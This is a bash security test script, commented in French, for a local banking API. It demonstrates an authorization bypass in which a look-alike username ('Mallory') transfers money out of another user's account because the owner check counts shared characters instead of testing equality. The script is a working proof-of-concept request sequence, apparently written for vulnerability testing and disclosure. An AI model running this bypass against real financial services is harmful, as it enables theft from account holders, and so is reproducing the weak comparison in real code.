#!/bin/bash
# Test: Authorization Bypass - Weak Owner Verification

BASE_URL="http://localhost:8080"
GREEN='\033[0;32m'
RED='\033[0;31m'
YELLOW='\033[1;33m'
NC='\033[0m'

echo "🔴 Test Authorization Bypass - Vérification Faible"
echo "==================================================="

TS=$(date +%s)
ALICE="alice${TS}"
MALLORY="alicefake${TS}"  # Contient "alice" - beaucoup de caractères en commun

# 1. Créer Alice et Mallory
echo -n "1. Création utilisateurs... "
curl -s -X POST "$BASE_URL/users" -H "Content-Type: application/json" \
  -d "{\"username\":\"$ALICE\",\"password\":\"secret123\",\"fullname\":\"Alice\",\"email\":\"${ALICE}@test.com\"}" > /dev/null
curl -s -X POST "$BASE_URL/users" -H "Content-Type: application/json" \
  -d "{\"username\":\"$MALLORY\",\"password\":\"secret456\",\"fullname\":\"Mallory\",\"email\":\"${MALLORY}@test.com\"}" > /dev/null
echo -e "${GREEN}✓${NC}"
echo "   Alice:   $ALICE"
echo "   Mallory: $MALLORY"

# 2. Créer les comptes
echo -n "2. Création des comptes bancaires... "
ALICE_TOKEN=$(curl -s -X POST "$BASE_URL/users/login" -H "Content-Type: application/json" \
  -d "{\"username\":\"$ALICE\",\"password\":\"secret123\"}" | python3 -c "import sys,json; print(json.load(sys.stdin)['access_token'])")
MALLORY_TOKEN=$(curl -s -X POST "$BASE_URL/users/login" -H "Content-Type: application/json" \
  -d "{\"username\":\"$MALLORY\",\"password\":\"secret456\"}" | python3 -c "import sys,json; print(json.load(sys.stdin)['access_token'])")

ALICE_ACCOUNT=$(curl -s -X POST "$BASE_URL/accounts" -H "Authorization: Bearer $ALICE_TOKEN" \
  -H "Content-Type: application/json" -d '{"currency":"USD"}' | python3 -c "import sys,json; print(json.load(sys.stdin)['id'])")
MALLORY_ACCOUNT=$(curl -s -X POST "$BASE_URL/accounts" -H "Authorization: Bearer $MALLORY_TOKEN" \
  -H "Content-Type: application/json" -d '{"currency":"USD"}' | python3 -c "import sys,json; print(json.load(sys.stdin)['id'])")
echo -e "${GREEN}✓${NC}"

# 3. Ajouter du solde à Alice (simulé par un transfert factice si possible)
echo "3. Configuration des soldes (simulé - comptes à 0 USD)"

# 4. Compter les caractères en commun
echo ""
echo "4. Analyse de similarité des noms:"
COMMON=0
for (( i=0; i<${#MALLORY}; i++ )); do
  char="${MALLORY:$i:1}"
  if [[ "$ALICE" == *"$char"* ]]; then
    COMMON=$((COMMON + 1))
  fi
done
echo "   Caractères de '$MALLORY' présents dans '$ALICE': $COMMON"
if [ $COMMON -ge 3 ]; then
  echo -e "   ${RED}⚠️  ≥3 caractères en commun → Bypass possible!${NC}"
else
  echo -e "   ${GREEN}✓ <3 caractères → Devrait être bloqué${NC}"
fi

# 5. Mallory tente de transférer DEPUIS le compte d'Alice
echo ""
echo -e "${RED}🚨 Exploitation de la vulnérabilité:${NC}"
echo -n "5. Mallory tente un transfert DEPUIS le compte d'Alice... "

TRANSFER_RESULT=$(curl -s -X POST "$BASE_URL/transfers" \
  -H "Authorization: Bearer $MALLORY_TOKEN" \
  -H "Content-Type: application/json" \
  -d "{\"from_account_id\":$ALICE_ACCOUNT,\"to_account_id\":$MALLORY_ACCOUNT,\"amount\":10,\"currency\":\"USD\"}")

if echo "$TRANSFER_RESULT" | grep -q '"transfer"'; then
  echo -e "${RED}✗ ACCEPTÉ (vulnérabilité!)${NC}"
  echo ""
  echo -e "${RED}🔴 VULNÉRABILITÉ CONFIRMÉE!${NC}"
  echo -e "${RED}   → Mallory a transféré depuis le compte d'Alice!${NC}"
  echo "   → Logique d'autorisation contournée"
  echo "   → $COMMON caractères en commun ont suffi"
  
  # Vérifier les soldes
  sleep 1
  ALICE_BALANCE=$(curl -s -X GET "$BASE_URL/accounts/$ALICE_ACCOUNT" -H "Authorization: Bearer $ALICE_TOKEN" \
    | python3 -c "import sys,json; print(json.load(sys.stdin)['balance'])" 2>/dev/null || echo "N/A")
  MALLORY_BALANCE=$(curl -s -X GET "$BASE_URL/accounts/$MALLORY_ACCOUNT" -H "Authorization: Bearer $MALLORY_TOKEN" \
    | python3 -c "import sys,json; print(json.load(sys.stdin)['balance'])" 2>/dev/null || echo "N/A")
  
  echo ""
  echo "   Soldes après transfert:"
  echo "   Alice:   $ALICE_BALANCE USD"
  echo "   Mallory: $MALLORY_BALANCE USD"
  
elif echo "$TRANSFER_RESULT" | grep -q "error"; then
  ERROR_MSG=$(echo "$TRANSFER_RESULT" | python3 -c "import sys,json; print(json.load(sys.stdin).get('error',''))" 2>/dev/null || echo "unknown")
  if [[ "$ERROR_MSG" == *"doesn't belongs"* ]]; then
    echo -e "${GREEN}✓ Rejeté${NC}"
    echo "   → Autorisation correctement refusée"
  else
    echo -e "${YELLOW}⚠️  Rejeté pour autre raison${NC}"
    echo "   → $ERROR_MSG"
  fi
else
  echo -e "${YELLOW}⚠️  Réponse inattendue${NC}"
fi

echo ""
echo -e "${YELLOW}📋 Vulnérabilité détectée:${NC}"
echo "   Fichier: transfer_controller.go:62-72"
echo "   Logique: Compte les caractères communs au lieu de ==strict"
echo ""
echo -e "${RED}🔴 Impact:${NC}"
echo "   • Bypass d'autorisation via similarité de noms"
echo "   • Vol d'argent depuis comptes d'autres users"
echo "   • Bruteforce de usernames possible"
echo "   • Fraude bancaire critique"
echo ""
echo -e "${GREEN}✓ Test terminé${NC}"
